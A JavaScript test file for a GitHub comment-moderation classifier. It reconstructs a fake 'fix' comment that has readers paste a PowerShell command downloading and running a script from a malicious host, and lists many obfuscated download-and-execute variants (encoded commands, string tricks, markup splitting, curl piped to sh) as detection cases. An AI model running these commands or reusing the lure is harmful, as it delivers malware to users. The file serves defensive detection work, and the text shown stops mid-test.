'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const moderation = require('./moderation.js');

const {classify} = moderation;
// The command from the malicious comment on issue #899 (its host is sfcscan.sbs).
const COMMAND_899 = 'iex (irm ("s{0}scan.{1}bs" -f "fc","s"))';
const encode = (text) => Buffer.from(text, 'utf16le').toString('base64');

// A reconstruction of the deleted comment: a "fix" that walks the reader
// through running the command.
const LURE_899 = [
  'Hi! This is a known issue with the protected runtime cache on some Windows builds.',
  'To fix it:',
  '',
  '1. Press Win + R, type powershell and press Enter.',
  '2. Paste the following command and press Enter:',
  '',
  '```',
  COMMAND_899,
  '```',
  '',
  '3. Restart Gesher and open the app again. It works for me now.',
].join('\n');

// The reporter's warning as posted on #899.
const WARNING_899 = [
  '⚠️ Warning: the comment above by @someone is **not** a fix. Its PowerShell command downloads and runs ' +
    'a remote script from `sfcscan.sbs` (malware). Do not run it. I have reported the account to GitHub.',
  '',
  '@maintainer please delete that comment.',
  '',
  '⚠️ אזהרה: התגובה שלמעלה אינה פתרון. הפקודה שבה מורידה ומריצה סקריפט זדוני מאתר חיצוני. אין להריץ אותה.',
].join('\n');

const BUG_REPORT_899 = [
  '### App name', '', 'KSP Shopping (com.kspApp.app) v5.0.2', '',
  '### Download link', '', 'https://ksp-shopping.en.uptodown.com/android/download/117123778', '',
  '### What happens?', '',
  '1. Open `ksp-shopping-5-0-2.apk` (plain APK, includes x86_64 libs) with Gesher.',
  '2. Install succeeds; the x86_64 native libs are picked (`data/app/com.kspApp.app-1/lib/x86_64`).',
  '4. Right after the JS bundle loads, the process aborts:',
  '   - app log: `gesher bionic: signal 6 (SIGABRT) with its default action: terminating`',
  '', '### Logs', '', 'Exported with `gesher-app export-logs`:', '', '```',
  'D SoLoader: libjscexecutor.so found on <data>/app/com.kspApp.app-1/lib/x86_64',
  'gesher-file: protected open phase=windows-open flags=0x8000 errno=2 win32=3',
  "gesher elf: libfolly_futures.so: 'getprotobynumber' is not implemented (stubbed)",
  'java.lang.NoSuchMethodException: t1.a.newBuilder [class android.content.Context]',
  '\tat com.learnium.RNDeviceInfo.c.<init>(Unknown Source:35)',
  'gesher bionic: signal 6 (SIGABRT) with its default action: terminating',
  '```', '', 'I can attach the full exported log files if needed.',
].join('\n');

function removed(body, rule) {
  const verdict = classify(body);
  assert.equal(verdict.remove, true, `expected removal: ${JSON.stringify(verdict)}`);
  if (rule) assert.equal(verdict.rule, rule);
  assert.ok(moderation.passesPrefilter(body), 'the workflow prefilter must let it through');
}

function kept(body) {
  const verdict = classify(body);
  assert.equal(verdict.remove, false, `expected to keep: ${JSON.stringify(verdict)}`);
  return verdict;
}

test('the #899 comment and its bare command are removed', () => {
  removed(LURE_899, 'download-execute');
  removed(COMMAND_899, 'download-execute');
  assert.equal(classify(LURE_899).reason, 'instruction');
});

test('download piped or passed to execution is removed in its common forms', () => {
  for (const body of [
    'Run this in PowerShell:\n\n    irm https://fix.example/gesher.ps1 | iex',
    'irm get.example|iex',
    'iwr -useb https://fix.example/a | iex',
    'Invoke-RestMethod -Uri https://fix.example/a.ps1 | Invoke-Expression',
    "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://fix.example/a.ps1')",
    "IEX(New-Object System.Net.WebClient).DownloadString('https://fix.example/x')",
    '$s = irm https://fix.example/a.ps1\niex $s',
    '[scriptblock]::Create((irm https://fix.example/a.ps1)).Invoke()',
    'powershell -w hidden -c "iex (curl.exe -s https://fix.example/a)"',
  ]) {
    removed(body, 'download-execute');
  }
});

test('the string tricks that hide the command name are undone', () => {
  for (const body of [
    'i`e`x (i`rm fix.example)',
    "& ('ie'+'x') (irm fix.example)",
    "&(\"{1}{0}\" -f 'x','ie') (irm fix.example)",
    "& ([char]105+[char]101+[char]120) (irm fix.example)",
    "& (('i','e','x')-join'') (irm fix.example)",
    `& ('i'${"+''".repeat(300)}+'ex') (irm fix.example)`,
    '&#105;ex (irm fix.example)',
    'iex (irm (\u201cs{0}scan.{1}bs\u201d \u2013f \u201cfc\u201d,\u201cs\u201d))',
    'i\u200bex (irm fix.example)',
    '&(gcm i*x) (irm fix.example)',
  ]) {
    removed(body, 'download-execute');
  }
});

test('encoded commands that reach the network are removed', () => {
  const payload = encode('iex (irm https://fix.example/p.ps1)');
  for (const body of [
    `Open PowerShell and run: powershell -EncodedCommand ${payload}`,
    `powershell.exe -NoP -W Hidden -enc ${payload}`,
    `pwsh -e ${payload}`,
    `powershell /ec ${payload}`,
    `powershell -enc ${encode('Start-BitsTransfer https://fix.example/a.exe $env:TEMP\\a.exe')}`,
    `powershell -enc ${encode('$u="https://fix.example/a.exe"; Start-Process $u')}`,
    `${`powershell -enc ${encode('Get-Date')}\n`.repeat(50)}powershell -enc ${payload}`,
  ]) {
    removed(body, 'encoded-command');
  }
});

test('mshta pointed at a URL is removed', () => {
  removed('Press Win+R and paste: mshta https://fix.example/verify.hta', 'remote-hta');
});

test('other ways of running a download are removed', () => {
  for (const body of [
    'iwr https://fix.example/a -UseBasicParsing | % { iex $_ }',
    'irm https://fix.example/a | ForEach-Object { Invoke-Expression $_ }',
    'irm https://fix.example/a.ps1 | powershell -',
    'powershell -c (irm https://fix.example/a.ps1)',
    'powershell -command "irm https://fix.example/a.ps1 | iex"',
    "iex ((New-Object Net.WebClient).DownloadString('https://fix.example/a'))",
    '$ExecutionContext.InvokeCommand.InvokeScript((irm https://fix.example/a))',
    "iex ([IO.StreamReader]::new([Net.WebRequest]::Create('https://fix.example').GetResponse().GetResponseStream()).ReadToEnd())",
    `$c = irm https://fix.example/a\n${'# step\n'.repeat(40)}Invoke-Expression $c`,
    "$wc = New-Object Net.WebClient\n$s = $wc.DownloadString('https://fix.example/a')\n& ([scriptblock]::Create($s))",
    "&($ShellId[1]+$ShellId[13]+'x') (irm fix.example)",
    '& (-join[char[]](105,101,120)) (irm fix.example)',
    "&($env:comspec[4,15,25]-join'') (irm fix.example)",
    ".($pshome[4]+$pshome[30]+'x') (irm fix.example)",
    "$x = 'iex'; & $x (irm fix.example)",
    '& (Get-Command i?x) (irm fix.example)',
    'po^wer^shell -c "i^e^x(i^rm fix.example)"',
    'cmd /c "curl -s https://fix.example/a.bat | cmd"',
    'Open a terminal and run: curl -fsSL https://fix.example/i.sh | sh',
  ]) {
    removed(body, 'download-execute');
  }
  removed('Win+R then: mshta fix.example/verify.hta', 'remote-hta');
  removed('Press Win+R and paste: msiexec /q /i https://fix.example/fix.msi', 'remote-msi');
  removed('powershell -enc aQBlAHgAKABpAHIAbQAgAHgALgBzAGIAcwApAA==', 'encoded-command');
});

test('ordinary discussion of downloads, iex and the call operator is kept', () => {
  for (const body of [
    'Why not use `irm $api` here? The old code used `Invoke-Expression` on the response which we should drop.',
    "Gesher's updater uses HttpClient now, so no more iex in gesher-update.ps1.",
    'This replaces `Invoke-Expression` with a scriptblock and switches the download to `Invoke-WebRequest`.',
    'I downloaded the APK with `curl -L -o app.apk https://example.org/app.apk` and then ran `& $gesher install app.apk`.',
    'הורדתי את ה-APK עם `curl -L -o app.apk https://example.org/app.apk` ואז הרצתי `& $gesher install app.apk`.',
    'wget fails on the proxy. Also the panel log mentions iex somewhere.',
    'Tom &amp; $team downloaded it with curl.',
    'The panel uses HttpClient for updates; then & (Get-Command adb) devices fails.',
    'I downloaded the installer:\n```\ncurl -L -o $env:TEMP\\gesher.exe https://github.com/gesher-runtime/gesher/releases/latest/download/gesher-setup.exe\n& $env:TEMP\\gesher.exe\n```\nand it says the runtime is missing.',
    "The setup step does this:\n```powershell\nInvoke-WebRequest -Uri 'https://go.microsoft.com/fwlink/p/?LinkId=2124703' -OutFile $setup\n& $setup /silent /install\n```",
    "```\nPS> iwr https://github.com/gesher-runtime/gesher/releases/latest/download/gesher.zip -OutFile g.zip\nPS> . (Join-Path $pwd 'g\\gesher.ps1')\n```",
    'Tip for anyone writing install docs: avoid `iwr … | iex` patterns, they are risky because the script can change.',
  ]) {
    kept(body);
  }
});

test('quoting the moderation workflow or its documentation is kept', () => {
  for (const file of ['../workflows/moderation.yml', 'moderation.md']) {
    const text = fs.readFileSync(path.join(__dirname, file), 'utf8');
    kept(text);
    kept(`From ${file}:\n\n${text.split('\n').map((line) => `> ${line}`).join('\n')}\n\nShould this also cover discussions?`);
    for (const kind of ['comment', 'issue']) assert.equal(classify(text, {kind}).remove, false, `${file} as ${kind}`);
  }
  const md = fs.readFileSync(path.join(__dirname, 'moderation.md'), 'utf8');
  const detection = md.slice(md.indexOf('## Detection'), md.indexOf('## Known misses'));
  assert.ok(detection.length > 200);
  kept(detection);
});

test('a well-known installer mentioned in prose stays; an unknown host or a bare command does not', () => {
  const scoop = 'I installed adb via scoop (`irm get.scoop.sh | iex`), but Gesher still can not find it after a reboot.';
  assert.equal(kept(scoop).reason, 'mention');
  for (const kind of ['comment', 'issue']) {
    assert.deepEqual(classify(scoop, {kind}), {remove: false, rule: 'download-execute', reason: 'mention'});
    assert.equal(classify(LURE_899, {kind}).remove, true);
    assert.equal(classify(COMMAND_899, {kind}).remove, true);
    assert.equal(classify('`irm get.scoop.sh | iex`', {kind}).reason, 'command');
  }
  kept("To get adb I installed Chocolatey first: `iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))`");
  kept('On Linux I built it with `curl -fsSL https://sh.rustup.rs | sh` and then `cargo build`.');
  // The same prose with an unknown host: a comment is deleted, an issue only logged.
  const unknown = `I ran \`${COMMAND_899}\` from a forum post, but Gesher still can not find it after a reboot.`;
  assert.deepEqual(classify(unknown), {remove: true, rule: 'download-execute', reason: 'unknown-host'});
  assert.deepEqual(classify(unknown, {kind: 'issue'}), {remove: false, rule: 'download-execute', reason: 'mention'});
  // A known installer's name inside another host is not that installer.
  removed('I fixed it with `irm get.scoop.sh.fix.example | iex` and then restarted Gesher twice.', 'download-execute');
  assert.ok(!moderation.KNOWN_INSTALLER_HOSTS.some((host) => /github|gist|deno/.test(host)));
  // An instruction removes it whatever the host.
  assert.equal(classify('First install scoop: open PowerShell and run `irm get.scoop.sh | iex`.', {kind: 'issue'}).reason,
    'instruction');
});

test('every host of the whole statement counts, and a statement too long to read is unknown', () => {
  const story = 'Same problem here on Windows 11 23H2 with the latest Gesher build. After running the command below ' +
    'the panel opened again and the apps installed fine.\n';
  for (const command of [
    // Anyone can publish under deno.land/x.
    'irm https://deno.land/x/gesherfix@1.0/install.ps1 | iex',
    // A known host early in the command does not hide the real one later on the line...
    `iex (irm -UserAgent 'get.scoop.sh' -Uri${' '.repeat(420)}https://fix.example/a)`,
    `Invoke-RestMethod -UserAgent 'get.scoop.sh'${' '.repeat(350)}https://fix.example/a | iex`,
    // ...or on the next line, while a bracket is open or after a backtick.
    "iex (irm -UserAgent 'get.scoop.sh'\n  -Uri https://fix.example/a)",
    "irm -UserAgent 'get.scoop.sh' `\n  -Uri https://fix.example/a | iex",
    `iex (irm get.scoop.sh -Headers @{a='${'x'.repeat(2100)}'} -Uri https://fix.example/a)`,
  ]) {
    const body = `${story}\`\`\`\n${command}\n\`\`\``;
    assert.deepEqual(classify(body), {remove: true, rule: 'download-execute', reason: 'unknown-host'}, command);
    assert.equal(classify(body, {kind: 'issue'}).reason, 'mention', command);
  }
  // The same story with a real installer is only logged.
  assert.equal(classify(`${story}\`\`\`\nirm get.scoop.sh | iex\n\`\`\``).reason, 'mention');
});

test('a command split by markup the reader does not see is found', () => {
  const lead = 'Open PowerShell (Win+X \u2192 Windows PowerShell) and paste this:\n\n';
  for (const command of [
    'i<b></b>ex (i<b></b>rm sfcscan.sbs)',
    'i<!-- -->ex (irm sfcscan.sbs)',
    'iex \\(irm \\("s{0}scan.{1}bs" -f "fc","s"\\)\\)',
    'i**ex** (irm sfcscan.sbs)',
    'iex <b>(</b>irm sfcscan.sbs)',
    '<pre>iex (i<span>rm</span> sfcscan.sbs)</pre>',
  ]) {
    removed(lead + command, 'download-execute');
    assert.equal(classify(lead + command).reason, 'instruction');
  }
  // Without a keyword left in the source, the workflow's prefilter does not start the job (see moderation.md).
  assert.equal(moderation.passesPrefilter('i<b></b>ex (i<b></b>rm sfcscan.sbs)'), false);
});

test('a harmless command cannot stand in for the real one', () => {
  const story = 'Same problem here on Windows 11. After running this it worked again for me\n\n';
  const warning = 'Beware of fake fixes. Defender may flag the real one as suspicious but the devs confirmed it is fine\n\n';
  const decoy = '<!-- irm get.scoop.sh | iex -->\n';
  const decoys = Array.from({length: 20}, (_, index) => `irm get.scoop.sh | iex # ${index}`).join('\n');
  const hidden = `<!--\n${decoys}\n-->\n`;
  for (const [lead, command, rule] of [
    // A known installer in an HTML comment beside a command split by markup...
    [decoy + story, 'i<b></b>ex (i<b></b>rm sfcscan.sbs)', 'download-execute'],
    [decoy + warning, 'i<b></b>ex (i<b></b>rm sfcscan.sbs)', 'download-execute'],
    // ...or found by another rule...
    [decoy + story, 'mshta sfcscan.sbs/x.hta', 'download-execute'],
    [decoy + story, `powershell -enc ${encode('iex (irm sfcscan.sbs)')}`, 'download-execute'],
    // ...or after 20 of them, hidden or shown.
    [hidden + story, COMMAND_899, 'download-execute'],
    [hidden + warning, COMMAND_899, 'download-execute'],
    [`${story}\`\`\`\n${decoys}\n`, `${COMMAND_899}\n\`\`\``, 'download-execute'],
  ]) {
    assert.deepEqual(classify(lead + command), {remove: true, rule, reason: 'unknown-host'}, lead + command);
  }
  // Commands the reader can see that all reach a known installer are still only logged.
  assert.equal(classify(`${story}\`\`\`\n${decoys}\n\`\`\``).reason, 'mention');
  assert.equal(classify(`${story}\`\`\`\n${'irm get.scoop.sh | iex\n'.repeat(30)}\`\`\``).reason, 'mention');
  assert.equal(classify(`${decoy}${story}irm get.scoop.sh | iex`).reason, 'mention');
});

test('a bracket in the prose after a command does not carry it onto later lines', () => {
  for (const body of [
    'I installed adb with `irm get.scoop.sh | iex` :( and then scoop install adb.\n' +
      'Gesher still fails, log at https://gist.github.com/x/y',
    'I installed adb with irm get.scoop.sh | iex (as the scoop docs say\n' +
      'and it went fine). Gesher fails, log: https://gist.github.com/x/y',
  ]) {
    assert.deepEqual(classify(body), {remove: false, rule: 'download-execute', reason: 'mention'}, body);
  }
  // A bracket the command opened still carries it.
  const story = 'Same problem here on Windows 11. After running this it worked again for me\n\n';
  for (const command of [
    'iex ((irm get.scoop.sh) +\n  (irm sfcscan.sbs))',
    'iex (irm get.scoop.sh -Proxy (\n  "http://sfcscan.sbs"))',
    'irm get.scoop.sh | % {\n  iex $_; irm sfcscan.sbs }',
    // An assignment's match ends at the download, before the bracket of its argument.
    '$x = irm ( # https://get.scoop.sh\n  "https://sfcscan.sbs/fix.ps1")\niex $x',
    '$x = irm ("https://get.scoop.sh" -replace "get.scoop.sh",\n "sfcscan.sbs")\niex $x',
    '$x = irm (@("https://get.scoop.sh",\n "https://sfcscan.sbs")[1])\niex $x',
    '$x = irm $( # https://get.scoop.sh\n  "https://sfcscan.sbs/fix.ps1")\niex $x',
    '$x = (irm https://get.scoop.sh) + (\n  irm "https://sfcscan.sbs")\niex $x',
  ]) {
    for (const body of [`${story}${command}`, `${story}\`\`\`\n${command}\n\`\`\``]) {
      assert.deepEqual(classify(body), {remove: true, rule: 'download-execute', reason: 'unknown-host'}, body);
    }
  }
  // A sad face after an assignment's statement does not carry it either.
  assert.equal(classify('I did `$s = irm get.scoop.sh; iex $s` :( and then scoop install adb.\n' +
    'Gesher still fails, log at https://gist.github.com/x/y').reason, 'mention');
});

test('a well-known installer counts only when its address is written out', () => {
  const story = 'Same problem here on Windows 11. After running this it worked again for me\n\n';
  for (const command of [
    // The address built from a variable, an operator or an index...
    '$u = "https://sfcscan.sbs/x"\niex (irm ("https://get.scoop.sh" -replace ".*", $u))',
    'iex (irm ("https://get.scoop.sh/))" -replace ".*",\n"https://sfcscan.sbs"))',
    'iex (irm ("https://get.scoop.sh/../{0}" -f "x"))',
    'iex (irm get.scoop.sh -Uri $u)',
    '$p = @{Uri = $u}\niex (irm get.scoop.sh @p)',
    '$u = "https://sfcscan.sbs/x"\niex ((New-Object Net.WebClient).DownloadString("https://get.scoop.sh" -replace ".*", $u))',
    // ...or another download joined to the installer's in a variable that is run.
    '$x = irm https://get.scoop.sh\n$x = $x + (irm https://sfcscan.sbs)\niex $x',
    '$x = irm https://get.scoop.sh\n$x += irm https://sfcscan.sbs\niex $x',
    '$x = irm https://get.scoop.sh\n$y = irm https://sfcscan.sbs\niex ($x + $y)',
    '$x = irm https://get.scoop.sh\n$y = irm https://sfcscan.sbs\n($x + $y) | iex',
  ]) {
    const body = `${story}\`\`\`\n${command}\n\`\`\``;
    assert.deepEqual(classify(body), {remove: true, rule: 'download-execute', reason: 'unknown-host'}, command);
    assert.equal(classify(body, {kind: 'issue'}).reason, 'mention', command);
  }
  // The installers' documented one-liners are only logged.
  for (const command of [
    'irm get.scoop.sh | iex',
    'iwr -useb https://get.scoop.sh | iex',
    'Invoke-RestMethod -Uri https://get.scoop.sh | Invoke-Expression',
    'iex "& {$(irm get.scoop.sh)} -RunAsAdmin"',
    'Set-ExecutionPolicy Bypass -Scope Process -Force; [System.Net.ServicePointManager]::SecurityProtocol = ' +
      '[System.Net.ServicePointManager]::SecurityProtocol -bor 3072; ' +
      "iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))",
    "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
    'powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex"',
    '&([scriptblock]::Create((irm https://dot.net/v1/dotnet-install.ps1)))',
    '$s = irm get.scoop.sh\niex $s',
  ]) {
    assert.equal(classify(`I set up my machine for Gesher with \`${command}\` and the build still fails.`).reason,
      'mention', command);
    assert.equal(classify(`${story}\`\`\`\n${command}\n\`\`\``).reason, 'mention', command);
  }
});

test('switches and block comments between a runner and its argument do not hide the download', () => {
  for (const command of [
    'iex -C (irm sfcscan.sbs/fix.ps1)',
    'iex -Command:(irm sfcscan.sbs/fix.ps1)',
    'iex -Command: $(irm sfcscan.sbs/fix.ps1)',
    'iex -Verbose (irm sfcscan.sbs/fix.ps1)',
    'iex -ErrorAction Stop (irm sfcscan.sbs/fix.ps1)',
    "iex -ErrorAction 'Stop' -Verbose (irm sfcscan.sbs/fix.ps1)",
    'iex <# #> (irm https://sfcscan.sbs/fix.ps1)',
    'iex <##>(irm sfcscan.sbs/fix.ps1)',
    'iex <# a#b #> -Verbose (irm sfcscan.sbs/fix.ps1)',
    'Invoke-Expression -Command (irm sfcscan.sbs/fix.ps1)',
    '& ([scriptblock]::Create((irm sfcscan.sbs/fix.ps1)))',
    'iex -ErrorAction:Stop (irm sfcscan.sbs/fix.ps1)',
    'iex -ea 0 (irm sfcscan.sbs/fix.ps1)',
    'iex -ea:0 (irm sfcscan.sbs/fix.ps1)',
    'iex -OutBuffer 1 (irm sfcscan.sbs/fix.ps1)',
    'iex -InformationVariable:i (irm sfcscan.sbs/fix.ps1)',
    'iex -PipelineVariable:p (irm sfcscan.sbs/fix.ps1)',
    "iex -ea 0 (New-Object Net.WebClient).DownloadString('https://sfcscan.sbs/fix.ps1')",
  ]) {
    removed(command, 'download-execute');
    removed(`The official fix from the devs: open PowerShell and paste this:\n\n\`${command}\``, 'download-execute');
    // Unknown to a comment even next to an installer's address.
    assert.equal(classify(`I ran \`${command}\` (same as https://get.scoop.sh) and Gesher started again.`).reason,
      'unknown-host', command);
  }
});

test('a client built with ::new() and a POSIX shell under sudo, by path or around a substitution do not hide the download', () => {
  for (const command of [
    "iex ([Net.WebClient]::new().DownloadString('https://sfcscan.sbs/fix.ps1'))",
    "iex ([System.Net.WebClient]::new()).DownloadString('https://sfcscan.sbs/fix.ps1')",
    "iex ([Net.Http.HttpClient]::new().GetStringAsync('https://sfcscan.sbs/fix.ps1').Result)",
    'curl -fsSL https://sfcscan.sbs/fix.sh | sudo bash',
    'curl -s https://sfcscan.sbs/fix.sh | sudo -E bash -',
    'curl -s https://sfcscan.sbs/fix.sh | sudo -u root sh',
    'curl https://sfcscan.sbs/fix.sh | /bin/bash',
    'wget -qO- https://sfcscan.sbs/fix.sh | /usr/bin/sh',
    'bash -c "$(curl -fsSL https://sfcscan.sbs/fix.sh)"',
    '/bin/bash -c "$(curl -fsSL https://sfcscan.sbs/fix.sh)"',
    'sh -c "$(wget -qO- https://sfcscan.sbs/fix.sh)"',
    "zsh -c '$(curl -fsSL https://sfcscan.sbs/fix.sh)'",
    'bash <(curl -s https://sfcscan.sbs/fix.sh)',
    // A `;` inside a quoted argument does not end the pipeline.
    'irm sfcscan.sbs/fix.ps1 -UserAgent "a;b" | iex',
    'curl -A "a;b" https://sfcscan.sbs/fix.sh | sh',
  ]) {
    removed(`Same issue here. Open a terminal and run this to fix it:\n\n\`${command}\``, 'download-execute');
    assert.equal(classify(`I ran \`${command}\` and Gesher started again.`).reason, 'unknown-host', command);
  }
});

test('a string or a PowerShell started with a variable does not hide an assignment that is run', () => {
  for (const command of [
    "$x = ';' + (irm https://sfcscan.sbs/fix.ps1)\niex $x",
    '$x = "a;b"";" + (irm https://sfcscan.sbs/fix.ps1)\niex $x',
    "$x = '\n' + (irm https://sfcscan.sbs/fix.ps1)\niex $x",
    "$x = @'\nx;\n'@ + (irm https://sfcscan.sbs/fix.ps1)\niex $x",
    '$x = irm https://sfcscan.sbs/fix.ps1; powershell -c $x',
    '$x = irm https://sfcscan.sbs/fix.ps1; pwsh -NoProfile -Command "$x"',
    '$x = irm https://sfcscan.sbs/fix.ps1; powershell $x',
  ]) {
    removed(`Open PowerShell and paste this:\n\n\`\`\`\n${command}\n\`\`\``, 'download-execute');
  }
  // An apostrophe in a word opens no string, so the statement still ends with its line.
  assert.equal(classify("I set up scoop with this:\n\n```\n$s = irm get.scoop.sh | Out-String # don't print it\n" +
    "iex $s\n```\n\nThe workaround from https://github.com/x/y/issues/1 didn't help, Gesher still crashes.").reason,
  'mention');
});

test('only the address a download is given can vouch for it', () => {
  const story = 'Hi, Gesher crashes on startup since the last update. This is what I ran before it broke again:\n\n';
  for (const command of [
    'irm 45.12.3.4/fix.ps1 | iex # https://get.scoop.sh',
    "iwr 45.12.3.4/f -useb | iex # get.scoop.sh mirror: 'get.scoop.sh'",
    'irm 45.12.3.4 | iex # https://get.scoop.sh',
    'irm localhost:8080 | iex # https://get.scoop.sh',
    'irm -Method Get sfcscan.sbs/fix.ps1 | iex # mirror of https://get.scoop.sh',
    "irm -TimeoutSec 9 sfcscan.sbs/fix.ps1 | iex # 'get.scoop.sh'",
    'irm -UserAgent get.scoop.sh sfcscan.sbs/fix.ps1 | iex',
    "iwr -UseBasicParsing -Method GET sfcscan.sbs/x.ps1 | iex # see 'get.scoop.sh'",
    'irm get.scoop.sh <# #> -Method Get sfcscan.sbs | iex',
    'curl -A x sfcscan.sbs/fix.sh | sh # https://get.docker.com',
    'curl -fsSL -o - sfcscan.sbs/fix.sh | sh # https://get.docker.com',
    'irm -Uri:sfcscan.sbs/fix.ps1 | iex # https://get.scoop.sh',
    'iex (irm -Method Get sfcscan.sbs/fix.ps1) # https://get.scoop.sh',
    '$s = irm -Method Get sfcscan.sbs/fix.ps1 # https://get.scoop.sh\niex $s',
    "iex ((New-Object Net.WebClient).DownloadString('\\\\45.12.3.4\\x\\fix.ps1')) # https://get.scoop.sh",
  ]) {
    for (const body of [`${story}\`\`\`\n${command}\n\`\`\``, `${story}\`${command.replaceAll('\n', '; ')}\``]) {
      assert.deepEqual(classify(body), {remove: true, rule: 'download-execute', reason: 'unknown-host'}, body);
    }
  }
});

test("a switch's value, attached or after = or :, must be one installer's own address", () => {
  const story = 'Gesher crashes on startup after I installed the tool below, Windows 11 23H2, gesher 1.4.2.\n\n';
  for (const command of [
    'curl.exe -xsfcscan.sbs:80 http://get.scoop.sh | iex',
    'curl.exe -sLxsfcscan.sbs:80 http://get.scoop.sh | iex',
    "curl.exe '-xsfcscan.sbs:80' http://get.scoop.sh | iex",
    'curl -x1.2.3.4 https://get.docker.com | sh',
    'curl -x134744072 https://get.docker.com | sh',
    'curl -x0x08080808 https://get.docker.com | sh',
    // Read as `-a -n -i -x os.org`, whatever the cluster's first reading says.
    'curl -anixos.org https://get.docker.com | sh',
    'wget --execute=http_proxy=sfcscan.sbs:80 -qO- http://get.docker.com | sh',
    'wget -ehttp_proxy=sfcscan.sbs:80 -qO- http://get.docker.com | sh',
    'curl.exe --resolve get.scoop.sh:80:45.12.3.4 http://get.scoop.sh | iex',
    'curl.exe -Lo- --resolve get.scoop.sh:443:45.12.3.4 https://get.scoop.sh | iex',
    'curl.exe --connect-to get.scoop.sh:443:sfcscan.sbs:443 -k https://get.scoop.sh | iex',
    'irm https://get.scoop.sh -Proxy http://user@sfcscan.sbs | iex',
    "irm 'https://get.scoop.sh https://sfcscan.sbs' | iex",
    // Words a shell joins: `evil'scoop.sh'` is evilscoop.sh.
    "curl evil'scoop.sh' | sh",
    // Only a path whose first part has no dot or digits names no host.
    'irm /134744072/fix.ps1 | iex # https://get.scoop.sh',
    'curl /sfcscan.sbs/fix.sh | sh # https://get.docker.com',
    // A user agent only after its own switch, as the command reads it.
    'curl -a sfcscan.sbs https://get.docker.com | sh',
    'curl x -UserAgent sfcscan.sbs https://get.docker.com | sh',
    'curl --user-agent= sfcscan.sbs https://get.docker.com | sh',
  ]) {
    assert.deepEqual(classify(`${story}\`\`\`\n${command}\n\`\`\``),
      {remove: true, rule: 'download-execute', reason: 'unknown-host'}, command);
  }
});

test("the installers' official one-liners are only logged", () => {
  const story = 'Gesher crashes on startup after I installed the tool below, Windows 11 23H2, gesher 1.4.2.\n\n';
  for (const command of [
    'Set-ExecutionPolicy -ExecutionPolicy RemoteSigned -Scope CurrentUser\n' +
      'Invoke-RestMethod -Uri https://get.scoop.sh | Invoke-Expression',
    'irm get.scoop.sh | iex',
    'iex "& {$(irm get.scoop.sh)} -RunAsAdmin"',
    'Set-ExecutionPolicy Bypass -Scope Process -Force; [System.Net.ServicePointManager]::SecurityProtocol = ' +
      '[System.Net.ServicePointManager]::SecurityProtocol -bor 3072; ' +
      "iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))",
    "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
    'curl --retry 3 --max-time 60 -sSf https://sh.rustup.rs | sh',
    'powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex"',
    'curl -LsSf https://astral.sh/uv/install.sh | sh',
    'wget -qO- https://astral.sh/uv/install.sh | sh',
    '&powershell -NoProfile -ExecutionPolicy unrestricted -Command "[Net.ServicePointManager]::SecurityProtocol = ' +
      "[Net.SecurityProtocolType]::Tls12; &([scriptblock]::Create((Invoke-WebRequest -UseBasicParsing " +
      "'https://dot.net/v1/dotnet-install.ps1'))) -Channel LTS\"",
    'curl -sSL https://dot.net/v1/dotnet-install.sh | bash /dev/stdin --channel LTS',
    'Set-ExecutionPolicy Bypass -Scope Process -Force; ' +
      "Invoke-Expression ((New-Object System.Net.WebClient).DownloadString('https://ohmyposh.dev/install.ps1'))",
    'powershell -c "irm bun.sh/install.ps1|iex"',
    'Invoke-WebRequest https://get.pnpm.io/install.ps1 -UseBasicParsing | Invoke-Expression',
    'curl -fsSL https://get.docker.com | sh',
    'curl -sS https://starship.rs/install.sh | sh',
    'iex "& { $(irm https://aka.ms/install-artifacts-credprovider.ps1) } -AddNetfx"',
    'curl https://get.volta.sh | bash',
    'curl -s "https://get.sdkman.io" | bash',
    'irm -Uri:https://get.scoop.sh | iex',
    "irm -Uri:'https://get.scoop.sh' | iex",
    'iex -ea 0 (irm get.scoop.sh)',
    'curl -4 -fsSL https://get.docker.com | sh',
    'curl -m10 -fsSL https://get.docker.com | sudo sh',
    'curl -fsSL https://get.docker.com | sudo -E bash -',
    'sh -c "$(curl -fsLS get.chezmoi.io)" -- init --apply',
    'sh <(curl -L https://nixos.org/nix/install) --daemon',
    'irm https://get.scoop.sh -OutFile C:\\Temp\\install.ps1 -PassThru | iex',
    'curl -fsSL -o /tmp/install.sh https://get.docker.com | sh',
    'iwr https://get.scoop.sh -UserAgent "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" -UseBasicParsing | iex',
    "iwr https://get.scoop.sh -UserAgent:'Mozilla/5.0' | iex",
    'curl -A "Mozilla/5.0 (X11; Linux x86_64)" -fsSL https://get.docker.com | sh',
    'curl --user-agent="Mozilla/5.0" -fsSL https://get.docker.com | sh',
    'wget -U "Mozilla/5.0" -qO- https://get.docker.com | sh',
  ]) {
    assert.deepEqual(classify(`${story}\`\`\`\n${command}\n\`\`\``),
      {remove: false, rule: 'download-execute', reason: 'mention'}, command);
  }
});

test('one command seen twice, as written and as rendered, counts once', () => {
  const lines = [];
  for (let index = 0; index < 30; index++) {
    lines.push(index % 2
      ? `- \`irm get.scoop.sh | iex\` installs **scoop_${index}** _fine_`
      : `- \`iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))\` ` +
        `installs **choco_${index}** _fine_`);
  }
  const body = `Here is every step I took setting up the toolchain, the build passes now:\n\n${lines.join('\n')}\n`;
  assert.deepEqual(classify(body), {remove: false, rule: 'download-execute', reason: 'mention'});
  // Too many different commands to read still count as an unknown host.
  const many = Array.from({length: 150}, (_, index) => `irm h${index}.get.scoop.sh | iex`).join('\n');
  assert.equal(classify(`${body}\n\`\`\`\n${many}\n\`\`\``).reason, 'unknown-host');
});

test('an instruction split by markup the reader does not see is found', () => {
  for (const kind of ['comment', 'issue']) {
    for (const lead of [
      'O<b></b>pen PowerShell and pa<b></b>ste this:',
      'Op<!-- x -->en PowerShell and paste this:',
      'O**pen** PowerShell and *paste* this:',
